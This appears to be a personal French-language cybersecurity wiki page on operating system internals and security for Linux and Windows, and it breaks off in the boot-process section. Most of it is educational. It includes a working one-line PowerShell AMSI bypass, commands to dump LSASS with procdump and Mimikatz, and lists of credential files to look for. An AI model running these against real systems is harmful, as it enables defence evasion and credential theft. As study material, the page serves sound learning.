### [📑 Accueil](https://github.com/menardrop-cpu/cybersecurity/wiki/Home)

***

### 📁 01. Fondations & Outils
* 🐍 [Python Basic : Syntaxe & Automatisation](https://github.com/menardrop-cpu/cybersecurity/wiki/Python-Basic)
* 🐚 [Bash : Manipulation de flux](https://github.com/menardrop-cpu/cybersecurity/wiki/Bash)
* 🐚 [Bash avancé & Scripting](https://github.com/menardrop-cpu/cybersecurity/wiki/Bash-avanc%C3%A9)
* 📄 [Scripts Python appliqués à la Sécurité](https://github.com/menardrop-cpu/cybersecurity/wiki/Script-Python-pour-la-s%C3%A9curit%C3%A9)
* 🔠 [HTML/CSS](https://github.com/menardrop-cpu/cybersecurity/wiki/HTLML-CSS)
* 💻 [Système d'exploitation](https://github.com/menardrop-cpu/cybersecurity/wiki/Syst%C3%A8me-d'exploitation)
(<html><head></head><body><h1>Systèmes d'Exploitation / Fondamentaux et Sécurité</h1>
<blockquote>
<p>Mes notes sur les systèmes d'exploitation : comment ils fonctionnent en interne et l'impact sécurité de chaque mécanisme.
Couvre Linux et Windows. Objectif : comprendre l'OS au niveau qui me permet d'attaquer ou de défendre intelligemment.</p>
</blockquote>
<hr>
<h2>Table des matières</h2>
<ol>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#1-%C3%A0-quoi-sert-un-os">À quoi sert un OS</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#2-architecture-g%C3%A9n%C3%A9rale-dun-os">Architecture générale d'un OS</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#3-le-kernel--le-c%C5%93ur-de-los">Le kernel / Le cœur de l'OS</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#4-les-processus-et-threads">Les processus et threads</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#5-la-gestion-m%C3%A9moire">La gestion mémoire</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#6-le-syst%C3%A8me-de-fichiers">Le système de fichiers</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#7-utilisateurs-permissions-privil%C3%A8ges">Utilisateurs, permissions, privilèges</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#8-linux--fondamentaux-et-s%C3%A9curit%C3%A9">Linux / Fondamentaux et sécurité</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#9-windows--fondamentaux-et-s%C3%A9curit%C3%A9">Windows / Fondamentaux et sécurité</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#10-boot-process-et-persistance">Boot process et persistance</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#11-journalisation-et-logs">Journalisation et logs</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#12-privilege-escalation--linux-et-windows">Privilege Escalation / Linux et Windows</a></li>
<li><a href="https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#13-m%C3%A9mo-rapide">Mémo rapide</a></li>
</ol>
<hr>
<h2>1. À quoi sert un OS</h2>
<p>Un système d'exploitation (OS) est l'intermédiaire entre le matériel et les applications. Sans lui, chaque programme devrait gérer lui-même la mémoire, les fichiers, le réseau, les périphériques. L'OS centralise tout ça et expose des APIs aux applications.</p>
<p><strong>Fonctions principales</strong> :</p>
<ul>
<li>Gestion des processus (qui s'exécute, quand, avec quelles ressources)</li>
<li>Gestion de la mémoire (allocation, isolation entre processus)</li>
<li>Gestion du système de fichiers (lecture/écriture, organisation)</li>
<li>Gestion des utilisateurs et permissions</li>
<li>Communication avec le matériel (drivers)</li>
<li>Sécurité (isolation, contrôle d'accès, journalisation)</li>
</ul>
<p><strong>Pourquoi un pentester doit comprendre l'OS</strong> :</p>
<p>Toute exploitation post-intrusion (privilege escalation, lateral movement, persistence) dépend de la maîtrise de l'OS. Sans cette base, on reste bloqué au niveau "user shell" sans pouvoir progresser.</p>
<p><strong>Les deux familles principales</strong> :</p>
<ul>
<li><strong>Unix-like</strong> (Linux, macOS, BSD, Solaris) / Open ou semi-open, philosophie modulaire</li>
<li><strong>Windows</strong> (NT-based) / Closed source, écosystème AD, dominant en entreprise</li>
</ul>
<hr>
<h2>2. Architecture générale d'un OS</h2>
<h3>Les couches d'abstraction</h3>
<pre><code>┌─────────────────────────────────────────┐
│   Applications utilisateur               │  ← Mes programmes (Firefox, Burp, etc.)
├─────────────────────────────────────────┤
│   Bibliothèques système (libc, .dll)     │  ← APIs standards
├─────────────────────────────────────────┤
│   Appels système (syscalls)              │  ← Interface entre user et kernel
├─────────────────────────────────────────┤
│   Kernel (noyau)                         │  ← Cœur de l'OS, mode privilégié
├─────────────────────────────────────────┤
│   Hardware (CPU, RAM, disque, réseau)    │  ← Matériel physique
└─────────────────────────────────────────┘
</code></pre>
<h3>User space vs Kernel space</h3>
<p>C'est la séparation fondamentale qui rend les OS modernes sécurisés.</p>
<p><strong>Kernel space (anneau 0)</strong> :</p>
<ul>
<li>Accès direct au matériel</li>
<li>Mode privilégié du CPU</li>
<li>Peut tout faire</li>
<li>Un crash ici = écran bleu / kernel panic</li>
</ul>
<p><strong>User space (anneau 3)</strong> :</p>
<ul>
<li>Accès indirect au matériel via syscalls</li>
<li>Mode restreint du CPU</li>
<li>Ne peut pas écrire directement en mémoire d'un autre processus</li>
<li>Un crash ici = juste l'application qui plante</li>
</ul>
<p><strong>Impact sécurité</strong> :</p>
<pre><code>Une vulnérabilité user space → l'attaquant a un shell utilisateur
Une vulnérabilité kernel space → l'attaquant a un contrôle total (LPE, Local Privilege Escalation)
</code></pre>
<p>Les exploits kernel sont les plus précieux car ils donnent un accès root/SYSTEM immédiat.</p>
<h3>Les syscalls / Les appels système</h3>
<p>Pont entre user space et kernel space. Quand une application veut faire quelque chose qui nécessite des privilèges (ouvrir un fichier, créer un processus, accéder au réseau), elle fait un syscall.</p>
<p><strong>Exemples Linux</strong> :</p>
<pre><code class="language-c">open()      // Ouvrir un fichier
read()      // Lire dans un fichier
write()     // Écrire dans un fichier
fork()      // Créer un nouveau processus
execve()    // Remplacer le processus actuel par un autre
socket()    // Créer un socket réseau
mmap()      // Mapper de la mémoire
</code></pre>
<p><strong>Pourquoi c'est important en sécurité</strong> :</p>
<ul>
<li><strong>EDR/AV</strong> / Les outils de détection hookent les syscalls pour observer le comportement</li>
<li><strong>Évasion</strong> / Les malwares avancés utilisent des syscalls directs pour éviter les hooks</li>
<li><strong>Sandbox escape</strong> / Exploiter une mauvaise gestion des syscalls pour s'échapper</li>
</ul>
<p><strong>En pratique</strong> :</p>
<pre><code class="language-bash"># Linux : strace montre tous les syscalls d'un processus
strace ls
# → open("/etc/ld.so.cache", O_RDONLY|O_CLOEXEC) = 3
# → read(3, "...", 832) = 832
# → openat(AT_FDCWD, ".", O_RDONLY|...) = 3
</code></pre>
<hr>
<h2>3. Le kernel / Le cœur de l'OS</h2>
<h3>Types de kernels</h3>
<p><strong>Kernel monolithique</strong> (Linux, BSD) / Tout est intégré au kernel : drivers, système de fichiers, réseau. Performant mais grand.</p>
<p><strong>Microkernel</strong> (QNX, Minix) / Minimal, juste ce qui est nécessaire. Drivers et services tournent en user space. Plus sûr mais plus lent.</p>
<p><strong>Hybrid kernel</strong> (Windows NT, macOS XNU) / Compromis entre les deux.</p>
<h3>Linux Kernel Modules (LKM)</h3>
<p>Le kernel Linux est modulaire. On peut charger/décharger des fonctionnalités à la volée :</p>
<pre><code class="language-bash"># Lister les modules chargés
lsmod

# Charger un module
sudo modprobe nf_conntrack

# Informations sur un module
modinfo nf_conntrack

# Décharger un module
sudo rmmod nf_conntrack
</code></pre>
<p><strong>Impact sécurité</strong> :</p>
<p>Les <strong>rootkits kernel</strong> s'installent souvent comme modules. Une fois chargés, ils peuvent :</p>
<ul>
<li>Cacher des processus</li>
<li>Cacher des fichiers</li>
<li>Hooker des syscalls pour intercepter/modifier les données</li>
<li>Persister à travers les reboots</li>
</ul>
<p><strong>Détection</strong> :</p>
<pre><code class="language-bash"># Comparer les processus visibles avec ce que le kernel rapporte
ps aux | wc -l
ls /proc | grep -E "^[0-9]+" | wc -l
# Si différent → suspect

# Vérifier les modules chargés non standards
lsmod | grep -v -E "^(Module|...)"
</code></pre>
<h3>Windows Kernel</h3>
<p>Windows utilise un kernel hybride (NT kernel). Les composants clés :</p>
<ul>
<li><strong>NTOSKRNL.EXE</strong> / Le kernel lui-même</li>
<li><strong>HAL.DLL</strong> / Hardware Abstraction Layer</li>
<li><strong>WIN32K.SYS</strong> / Sous-système graphique (souvent vulnérable)</li>
<li><strong>NTDLL.DLL</strong> / Interface user-mode vers le kernel</li>
</ul>
<p><strong>Drivers signés</strong> : Depuis Windows Vista, les drivers kernel doivent être signés numériquement. Cela complique l'installation de rootkits, mais les attaquants utilisent :</p>
<ul>
<li>Des drivers légitimes vulnérables (BYOVD / Bring Your Own Vulnerable Driver)</li>
<li>Des certificats compromis ou volés</li>
</ul>
<hr>
<h2>4. Les processus et threads</h2>
<h3>Différence processus vs thread</h3>
<p><strong>Processus</strong> / Un programme en cours d'exécution. Possède sa propre mémoire isolée, ses fichiers ouverts, ses permissions.</p>
<p><strong>Thread</strong> / Unité d'exécution à l'intérieur d'un processus. Plusieurs threads dans un même processus partagent la mémoire.</p>
<pre><code>Processus Firefox
├── Thread principal (interface)
├── Thread réseau (téléchargements)
├── Thread JavaScript (par onglet)
└── Thread audio
</code></pre>
<h3>Cycle de vie d'un processus</h3>
<pre><code>1. fork() ou CreateProcess() → naissance
2. exec() → chargement du code
3. running → exécution
4. waiting → en attente (I/O, signal)
5. terminated → fin (exit, kill, segfault)
</code></pre>
<h3>Voir les processus</h3>
<p><strong>Linux</strong> :</p>
<pre><code class="language-bash"># Tous les processus en cours
ps aux
ps -ef

# Arbre des processus
pstree -p

# Processus en temps réel
top
htop  # version améliorée

# Informations détaillées d'un processus
cat /proc/&lt;PID&gt;/status
cat /proc/&lt;PID&gt;/cmdline
ls -la /proc/&lt;PID&gt;/  # fichiers ouverts, mémoire, etc.
</code></pre>
<p><strong>Windows</strong> :</p>
<pre><code class="language-powershell"># Liste des processus
tasklist
Get-Process

# Détails d'un processus
Get-Process notepad | Format-List *

# Tuer un processus
taskkill /PID 1234 /F
Stop-Process -Id 1234 -Force
</code></pre>
<h3>Impact sécurité des processus</h3>
<p><strong>Process injection</strong> / Injecter du code dans un processus légitime. Technique très utilisée par les malwares pour échapper aux EDR.</p>
<pre><code>Techniques classiques :
- DLL injection (Windows)
- Process Hollowing (créer un processus suspendu et remplacer son code)
- APC Injection (Asynchronous Procedure Call)
- Reflective DLL Injection (sans toucher au disque)
</code></pre>
<p><strong>Pourquoi c'est efficace</strong> : Le processus injecté est légitime (Chrome, explorer.exe), donc l'AV/EDR ne le bloque pas.</p>
<p><strong>Détection</strong> :</p>
<ul>
<li>Comparer les modules chargés (<code>Get-Process | Get-ProcessModule</code>)</li>
<li>Sysmon Event ID 8 (CreateRemoteThread)</li>
<li>Sysmon Event ID 10 (ProcessAccess)</li>
</ul>
<hr>
<h2>5. La gestion mémoire</h2>
<h3>Mémoire virtuelle</h3>
<p>Chaque processus voit un espace mémoire <strong>virtuel</strong> géré par l'OS. Cet espace est mappé sur la mémoire physique de manière transparente.</p>
<pre><code>Mémoire virtuelle du processus       Mémoire physique réelle
┌─────────────────────┐
│  0x0000000000000000 │
│  ...                │
│  Code (.text)       │ → page 4242 RAM
│  Données (.data)    │ → page 7831 RAM
│  Heap               │ → page 1024 RAM
│  ...                │
│  Stack              │ → page 9999 RAM
│  ...                │
│  0xFFFFFFFFFFFFFFFF │
└─────────────────────┘
</code></pre>
<p><strong>Avantages</strong> :</p>
<ul>
<li>Isolation entre processus (firefox ne peut pas lire la mémoire de chrome)</li>
<li>Plus de mémoire utilisable qu'il n'y en a physiquement (swap)</li>
<li>Sécurité (pages non exécutables, ASLR)</li>
</ul>
<h3>Layout d'un processus en mémoire</h3>
<pre><code>0xFFFFFFFF ┌──────────────────┐
           │  Kernel space    │  ← Inaccessible en user mode
           ├──────────────────┤
           │  Stack           │  ← Variables locales, retours de fonction
           │  ↓ (grows down)  │
           │                  │
           │  ↑ (grows up)    │
           │  Heap            │  ← malloc(), new, allocations dynamiques
           ├──────────────────┤
           │  BSS             │  ← Variables non initialisées
           │  Data            │  ← Variables initialisées
           │  Text (code)     │  ← Instructions du programme
0x00000000 └──────────────────┘
</code></pre>
<h3>Vulnérabilités mémoire classiques</h3>
<p><strong>Buffer Overflow</strong> :</p>
<pre><code class="language-c">void vulnerable() {
    char buffer[64];
    gets(buffer);  // Pas de limite de taille → overflow possible
}
</code></pre>
<p>Si l'attaquant envoie 100 caractères, les 36 caractères en trop écrasent la mémoire adjacente, potentiellement l'adresse de retour de la fonction → exécution de code arbitraire.</p>
<p><strong>Use-After-Free</strong> :</p>
<pre><code class="language-c">char *p = malloc(100);
free(p);
strcpy(p, "data");  // Utilisation après libération → comportement indéfini
</code></pre>
<p><strong>Heap Overflow</strong> / Format String / Integer Overflow** / etc.</p>
<h3>Protections modernes</h3>
<p><strong>ASLR (Address Space Layout Randomization)</strong> / Les adresses des sections mémoire (stack, heap, libraries) sont randomisées à chaque exécution. Empêche les exploits qui dépendent d'adresses connues.</p>
<pre><code class="language-bash"># Vérifier l'ASLR sur Linux
cat /proc/sys/kernel/randomize_va_space
# 0 = désactivé, 1 = partiel, 2 = complet (par défaut)
</code></pre>
<p><strong>DEP/NX (Data Execution Prevention)</strong> / Marquage des pages mémoire comme "non exécutables". Empêche l'exécution de code depuis la stack ou le heap.</p>
<p><strong>Stack Canaries</strong> / Valeur aléatoire placée entre les variables locales et l'adresse de retour. Vérifiée avant le retour de fonction. Si modifiée → crash contrôlé.</p>
<p><strong>RELRO / Fortify Source / PIE</strong> / Autres protections du compilateur GCC.</p>
<h3>Vérifier les protections d'un binaire</h3>
<pre><code class="language-bash"># Outil checksec
checksec --file=/bin/ls

# Sortie typique
RELRO     STACK CANARY  NX     PIE     FORTIFY
Full      Yes           Yes    Yes     Yes
</code></pre>
<hr>
<h2>6. Le système de fichiers</h2>
<h3>Structure générale</h3>
<p>Un système de fichiers organise les données sur le disque. Les principaux :</p>

OS | Système de fichiers | Caractéristiques
-- | -- | --
Linux | ext4 | Standard, fiable, journal
Linux | btrfs, ZFS | Snapshots, copy-on-write
Linux | XFS | Performance grands volumes
Windows | NTFS | Permissions, journal, encryption
Windows | ReFS | Plus moderne, intégrité
Mac | APFS | Snapshots, encryption


<h3>Hiérarchie Linux (FHS / Filesystem Hierarchy Standard)</h3>
<pre><code>/
├── bin/        # Binaires essentiels (ls, cat, mv)
├── boot/       # Kernel + bootloader
├── dev/        # Périphériques (disques, terminaux)
├── etc/        # Fichiers de configuration système
├── home/       # Répertoires utilisateurs (/home/pierre)
├── lib/        # Bibliothèques partagées (.so)
├── media/      # Points de montage temporaires (USB, CD)
├── mnt/        # Points de montage permanents
├── opt/        # Logiciels optionnels
├── proc/       # Système de fichiers virtuel (état du kernel)
├── root/       # Home de l'utilisateur root
├── sbin/       # Binaires système (mount, fdisk)
├── srv/        # Données pour services
├── sys/        # Système de fichiers virtuel (matériel)
├── tmp/        # Fichiers temporaires (vidé au reboot)
├── usr/        # Programmes installés par l'utilisateur
└── var/        # Données variables (logs, caches, mails)
</code></pre>
<h3>Hiérarchie Windows</h3>
<pre><code>C:\
├── Program Files\      # Logiciels 64-bit
├── Program Files (x86)\ # Logiciels 32-bit
├── ProgramData\        # Données partagées entre utilisateurs
├── Users\              # Profils utilisateurs
│   ├── Public\
│   └── Pierre\
│       ├── AppData\    # Données d'applications
│       │   ├── Local\
│       │   ├── LocalLow\
│       │   └── Roaming\
│       ├── Desktop\
│       └── Documents\
├── Windows\
│   ├── System32\       # Binaires système 64-bit (oui c'est confus)
│   ├── SysWOW64\       # Binaires système 32-bit
│   ├── Temp\
│   └── ...
└── Boot\               # Bootloader
</code></pre>
<h3>Fichiers à connaître en pentest</h3>
<p><strong>Linux</strong> :</p>
<pre><code class="language-bash"># Comptes utilisateurs
/etc/passwd              # Liste des users (lisible par tous)
/etc/shadow              # Hashes des mots de passe (root only)
/etc/group               # Groupes
/etc/sudoers             # Permissions sudo

# Configuration
/etc/hosts               # Mapping IP → hostname
/etc/resolv.conf         # Serveurs DNS
/etc/ssh/sshd_config     # Configuration SSH server
/etc/crontab             # Tâches planifiées

# Logs
/var/log/auth.log        # Authentifications (Debian/Ubuntu)
/var/log/secure          # Authentifications (RedHat/CentOS)
/var/log/syslog          # Logs système généraux
/var/log/apache2/*.log   # Logs Apache
/var/log/nginx/*.log     # Logs Nginx

# Données sensibles à chercher en pentest
~/.bash_history          # Historique des commandes
~/.ssh/id_rsa            # Clés SSH privées
~/.ssh/known_hosts       # Hosts connus
~/.ssh/authorized_keys   # Clés autorisées
~/.aws/credentials       # Credentials AWS
~/.docker/config.json    # Credentials Docker
</code></pre>
<p><strong>Windows</strong> :</p>
<pre><code class="language-cmd"># Configuration
C:\Windows\System32\config\SAM       # Base SAM (hashes locaux)
C:\Windows\System32\config\SYSTEM    # Clé de chiffrement SAM
C:\Windows\System32\drivers\etc\hosts # Hosts
C:\Windows\WindowsUpdate.log         # Logs Windows Update

# Logs
C:\Windows\System32\winevt\Logs\      # Event Logs (.evtx)
  - Security.evtx
  - System.evtx
  - Application.evtx

# Données sensibles
C:\Users\&lt;user&gt;\NTUSER.DAT            # Registry du user
C:\Users\&lt;user&gt;\AppData\Roaming\      # Données apps
C:\Users\&lt;user&gt;\Documents\            # Documents utilisateur
</code></pre>
<h3>Permissions et ACL</h3>
<p><strong>Linux / Modèle UGO (User, Group, Other)</strong> :</p>
<pre><code class="language-bash">ls -la /etc/passwd
-rw-r--r-- 1 root root 2547 May 27 10:00 /etc/passwd

# Décomposition :
# - : type (- file, d directory, l link)
# rw- : permissions owner (read, write, no execute)
# r-- : permissions group (read only)
# r-- : permissions other (read only)
</code></pre>
<p><strong>Permissions spéciales</strong> :</p>
<ul>
<li><strong>SUID</strong> (<code>chmod 4755</code>) / Le binaire s'exécute avec les droits du propriétaire</li>
<li><strong>SGID</strong> (<code>chmod 2755</code>) / Idem avec le groupe</li>
<li><strong>Sticky bit</strong> (<code>chmod 1777</code>) / Seul le propriétaire peut supprimer</li>
</ul>
<p><strong>Impact sécurité majeur</strong> : Les binaires SUID root sont une source classique de privilege escalation.</p>
<pre><code class="language-bash"># Lister tous les SUID root
find / -perm -4000 -user root 2&gt;/dev/null

# Exemples de SUID légitimes
/usr/bin/sudo
/usr/bin/passwd
/bin/ping
/bin/su

# Si un binaire non standard est SUID, c'est suspect
</code></pre>
<p><strong>Site de référence</strong> : <a href="https://gtfobins.github.io/">GTFOBins</a> liste les binaires UNIX qui peuvent être abusés pour escalader (vim SUID, awk SUID, etc.).</p>
<p><strong>Windows / ACL (Access Control Lists)</strong> :</p>
<p>Windows utilise un système beaucoup plus granulaire :</p>
<pre><code class="language-powershell"># Voir les ACL d'un fichier
Get-Acl C:\sensitive.txt | Format-List

# Voir les permissions effectives
icacls C:\sensitive.txt

# Sortie type :
# BUILTIN\Administrators:(F)       # Full control
# NT AUTHORITY\SYSTEM:(F)
# Users:(R,X)                       # Read + Execute
</code></pre>
<hr>
<h2>7. Utilisateurs, permissions, privilèges</h2>
<h3>Comptes Linux</h3>
<pre><code class="language-bash"># Lister les utilisateurs
cat /etc/passwd

# Format : username:x:UID:GID:GECOS:home:shell
# root:x:0:0:root:/root:/bin/bash
# pierre:x:1000:1000:Pierre,,,:/home/pierre:/bin/bash
# www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
</code></pre>
<p><strong>Utilisateurs spéciaux</strong> :</p>
<ul>
<li><strong>root</strong> (UID 0) / Pouvoirs absolus</li>
<li><strong>System users</strong> (UID 1-999) / Comptes pour services (www-data, mysql, postgres)</li>
<li><strong>Regular users</strong> (UID 1000+) / Comptes humains</li>
</ul>
<p><strong>Sudoers</strong> :</p>
<pre><code class="language-bash"># Configuration sudo
cat /etc/sudoers
# pierre  ALL=(ALL) NOPASSWD: /usr/bin/apt update

# Ma config sudo
sudo -l
</code></pre>
<h3>Comptes Windows</h3>
<p><strong>Types de comptes</strong> :</p>
<ul>
<li><strong>SYSTEM</strong> / Compte le plus privilégié (équivalent à root)</li>
<li><strong>Administrator</strong> / Admin local</li>
<li><strong>Standard User</strong> / Utilisateur sans privilèges</li>
<li><strong>Guest</strong> / Compte invité (désactivé par défaut)</li>
<li><strong>Service accounts</strong> / NetworkService, LocalService</li>
</ul>
<p><strong>Voir les comptes</strong> :</p>
<pre><code class="language-cmd"># CLI
net user
net localgroup administrators

# PowerShell
Get-LocalUser
Get-LocalGroupMember -Group "Administrators"
</code></pre>
<h3>Tokens et privilèges Windows</h3>
<p>Windows utilise un système de <strong>tokens d'accès</strong> qui contiennent les SID (Security Identifiers) et privilèges du processus.</p>
<pre><code class="language-powershell"># Voir mes privilèges actuels
whoami /priv
whoami /groups

# Privilèges critiques à chercher :
# SeImpersonatePrivilege   → exploits Potato (PrintSpoofer, JuicyPotato)
# SeDebugPrivilege         → debug de tout processus
# SeBackupPrivilege        → lecture de fichiers protégés
# SeRestorePrivilege       → écriture dans des emplacements protégés
</code></pre>
<hr>
<h2>8. Linux / Fondamentaux et sécurité</h2>
<h3>Distributions et environnements</h3>
<pre><code>Familles principales :

Debian-based     : Debian, Ubuntu, Kali, Mint
                   → apt, dpkg

Red Hat-based    : RHEL, CentOS, Fedora, Rocky Linux
                   → dnf, rpm, yum

Arch-based       : Arch, Manjaro
                   → pacman

Alpine           : minimaliste, utilisé dans Docker
                   → apk
</code></pre>
<h3>Shells</h3>
<p>Le shell est l'interface CLI. Plusieurs disponibles :</p>
<pre><code class="language-bash"># Voir mon shell actuel
echo $SHELL

# Shells courants
/bin/sh       # POSIX shell minimal
/bin/bash     # Bourne Again Shell (standard Linux)
/bin/zsh      # Z shell (plus moderne)
/bin/fish     # Friendly Interactive Shell
/bin/dash     # Debian Almquist Shell
</code></pre>
<h3>Commandes essentielles</h3>
<pre><code class="language-bash"># Navigation
pwd                   # Répertoire courant
cd /chemin            # Changer de répertoire
ls -la                # Lister fichiers (avec cachés)
find / -name "*.conf" # Chercher des fichiers

# Manipulation de fichiers
cat fichier           # Afficher le contenu
less fichier          # Pagination
head -n 20 fichier    # 20 premières lignes
tail -f /var/log/...  # Suivre les logs en live
grep "pattern" fichier # Chercher dans le fichier
sed 's/old/new/g'     # Remplacer
awk '{print $1}'      # Extraire des colonnes

# Permissions
chmod 755 script.sh   # Changer permissions
chown user:group file # Changer propriétaire
sudo commande         # Exécuter en tant que root

# Processus
ps aux                # Lister les processus
kill -9 1234          # Tuer un processus
top / htop            # Monitor temps réel

# Réseau
ip a                  # Adresses IP (nouveau)
ifconfig              # Idem (ancien)
ss -tunlp             # Ports en écoute
netstat -tunlp        # Idem (ancien)
ping target.com
curl https://target.com
wget https://target.com/file
</code></pre>
<h3>Sécurité Linux / Mécanismes natifs</h3>
<p><strong>SELinux (Security-Enhanced Linux)</strong> :</p>
<p>Système de contrôle d'accès obligatoire (MAC). Au lieu des permissions UGO classiques (DAC), SELinux applique des politiques strictes.</p>
<pre><code class="language-bash"># État SELinux
getenforce
# Enforcing : SELinux actif et bloquant
# Permissive : SELinux actif mais log seulement
# Disabled : désactivé

# Voir les contextes SELinux
ls -Z /etc/passwd
# -rw-r--r--. root root system_u:object_r:passwd_file_t:s0 /etc/passwd
</code></pre>
<p><strong>AppArmor</strong> :</p>
<p>Alternative à SELinux, plus simple à configurer. Utilisé par Ubuntu.</p>
<pre><code class="language-bash"># État
sudo aa-status

# Voir les profils
ls /etc/apparmor.d/
</code></pre>
<p><strong>Capabilities</strong> :</p>
<p>Système plus granulaire que SUID. Au lieu de donner tous les droits root, on donne une "capability" précise.</p>
<pre><code class="language-bash"># Lister les capabilities
capsh --print

# Voir les capabilities d'un binaire
getcap /bin/ping
# /bin/ping = cap_net_raw+ep

# Chercher tous les binaires avec capabilities
getcap -r / 2&gt;/dev/null
</code></pre>
<p><strong>Impact sécurité</strong> : Comme les SUID, les capabilities mal configurées sont des sources de privilege escalation.</p>
<h3>Cron jobs / Persistance</h3>
<pre><code class="language-bash"># Crontab d'un utilisateur
crontab -l
crontab -e

# Crontab système
cat /etc/crontab
ls /etc/cron.d/
ls /etc/cron.daily/
ls /etc/cron.hourly/

# Format crontab :
# minute heure jour-mois mois jour-semaine commande
# 0 3 * * * /backup.sh           → tous les jours à 3h
# */5 * * * * /script.sh          → toutes les 5 minutes
</code></pre>
<p><strong>Impact sécurité</strong> : Si un cron job exécuté par root est éditable par un utilisateur normal, c'est une porte ouverte vers root.</p>
<pre><code class="language-bash"># En pentest, je cherche les cron jobs éditables
find /etc/cron* -writable 2&gt;/dev/null
find / -name "*.sh" -writable 2&gt;/dev/null
</code></pre>
<h3>Systemd / Services</h3>
<p>Sur les Linux modernes, systemd gère les services.</p>
<pre><code class="language-bash"># Lister les services
systemctl list-units --type=service

# État d'un service
systemctl status apache2

# Démarrer / Arrêter / Redémarrer
sudo systemctl start apache2
sudo systemctl stop apache2
sudo systemctl restart apache2

# Activer au démarrage
sudo systemctl enable apache2

# Logs d'un service
journalctl -u apache2 -f
</code></pre>
<hr>
<h2>9. Windows / Fondamentaux et sécurité</h2>
<h3>Versions Windows</h3>
<pre><code>Client :
- Windows XP, 7, 8.1, 10, 11

Server :
- Windows Server 2003, 2008, 2012, 2016, 2019, 2022

Architecture :
- NT-based (depuis NT 3.1 en 1993)
- 32-bit (x86) ou 64-bit (x64)
</code></pre>
<h3>Le Registre Windows</h3>
<p>Base de données hiérarchique stockant la configuration de l'OS et des applications. Composé de 5 ruches (hives) principales :</p>
<pre><code>HKEY_LOCAL_MACHINE (HKLM)         # Config machine
├── SAM                            # Comptes locaux + hashes
├── SECURITY                       # Politiques de sécurité
├── SOFTWARE                       # Apps installées
├── SYSTEM                         # Config système
└── HARDWARE

HKEY_CURRENT_USER (HKCU)          # Config utilisateur courant
HKEY_USERS (HKU)                  # Tous les profils utilisateurs
HKEY_CLASSES_ROOT (HKCR)          # Associations fichiers
HKEY_CURRENT_CONFIG (HKCC)        # Config matériel courante
</code></pre>
<h3>Outils CLI Windows</h3>
<p><strong>CMD (Command Prompt)</strong> :</p>
<pre><code class="language-cmd">dir                     # Lister fichiers
cd C:\                  # Changer répertoire
type file.txt           # Afficher contenu
copy src dest           # Copier
move src dest           # Déplacer
del file                # Supprimer
mkdir folder            # Créer dossier
tasklist                # Processus
taskkill /PID 1234 /F   # Tuer processus
ipconfig /all           # Config réseau
netstat -anob           # Connexions réseau
systeminfo              # Infos système
whoami /all             # Mon utilisateur + groupes + privs
</code></pre>
<p><strong>PowerShell</strong> (préféré aujourd'hui) :</p>
<pre><code class="language-powershell">Get-ChildItem           # Équivalent ls
Get-Content file.txt    # Équivalent cat
Get-Process             # Processus
Stop-Process -Id 1234   # Tuer processus
Get-Service             # Services
Get-NetIPAddress        # IPs
Get-NetTCPConnection    # Connexions TCP
Get-LocalUser           # Utilisateurs locaux
Get-EventLog Security   # Event logs
</code></pre>
<h3>Sécurité Windows / Mécanismes natifs</h3>
<p><strong>UAC (User Account Control)</strong> :</p>
<p>Demande confirmation avant d'élever les privilèges. Introduit avec Vista, contournable via plusieurs techniques (fodhelper, eventvwr, etc.).</p>
<p><strong>Windows Defender</strong> :</p>
<p>AV intégré depuis Windows 8. EDR avec ATP depuis Windows 10. Détection comportementale + signatures.</p>
<p><strong>AMSI (Antimalware Scan Interface)</strong> :</p>
<p>Interface qui permet aux applications (PowerShell, Office) de soumettre leur contenu à l'AV avant exécution. Cible privilégiée d'évasion :</p>
<pre><code class="language-powershell"># Désactivation AMSI (technique connue, souvent patchée)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
</code></pre>
<p><strong>Windows Firewall</strong> :</p>
<p>Pare-feu intégré. Configurable via :</p>
<pre><code class="language-powershell">Get-NetFirewallRule | Where-Object Enabled -eq True
New-NetFirewallRule -DisplayName "Block X" -Direction Inbound -Action Block
</code></pre>
<p><strong>BitLocker</strong> :</p>
<p>Chiffrement complet du disque. Protège les données si la machine est volée.</p>
<h3>LSASS / Le coffre-fort Windows</h3>
<p>Local Security Authority Subsystem Service est le processus qui gère l'authentification. Il garde en mémoire :</p>
<ul>
<li>Les hashes NTLM des utilisateurs connectés</li>
<li>Les tickets Kerberos</li>
<li>Les mots de passe en clair (parfois, selon config)</li>
</ul>
<p><strong>C'est la cible numéro 1 de Mimikatz</strong>. Dumper LSASS = obtenir tous les credentials des sessions actives.</p>
<pre><code class="language-cmd"># Dump LSASS (Administrator requis)
procdump.exe -ma lsass.exe lsass.dmp

# Analyse offline avec Mimikatz
mimikatz.exe
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
</code></pre>
<p><strong>Protections</strong> :</p>
<ul>
<li><strong>Credential Guard</strong> (Windows 10+) / LSASS isolé dans un environnement virtualisé</li>
<li><strong>LSA Protection</strong> / LSASS protégé contre l'accès en mémoire</li>
<li><strong>PPL (Protected Process Light)</strong> / LSASS exécuté comme processus protégé</li>
</ul>
<hr>
<h2>10. Boot process et persistance</h2>
<h3>Boot Linux moderne</h3>
<pre><code>1. BIOS/UEFI                          ← Vérification du matériel
2. Bootloader (GRUB)                  ← Choix du kernel
3. Kernel Linux                       ← Chargement en RAM
4. initramfs                          ← Système temporaire pour mounter le vrai root
